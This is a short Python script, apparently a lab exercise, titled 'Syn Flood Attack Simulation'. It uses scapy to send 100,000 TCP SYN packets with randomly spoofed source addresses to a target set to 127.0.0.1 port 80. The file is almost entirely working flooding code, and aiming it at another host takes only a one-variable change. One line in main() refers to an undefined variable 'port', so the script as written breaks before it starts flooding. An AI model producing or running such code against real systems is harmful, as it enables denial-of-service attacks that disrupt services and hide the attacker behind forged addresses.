import random, time
from scapy.all import *

target = "127.0.0.1"
target_port = 80
packets = 100000
c=0
def flood():
    global c
    for i in range(packets):
        ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        print(ip)
        port = random.randint(10,1000)
        iplayer = IP(src=ip, dst=target)
        tcplayer = TCP(sport=port, dport=target_port, flags="S", seq=random.randint(1000,9000))
        packet = iplayer/tcplayer
        send(packet, verbose=0)
        c+=1
        print(f"Sent {c} packets")
        time.sleep(0.001)


def main():
    print("Syn Flood Attack Simulation")
    print(f"target: {target}:{port} | packets: {packets}")
    flood()
    print(f"Total packets sent: {c}")

main()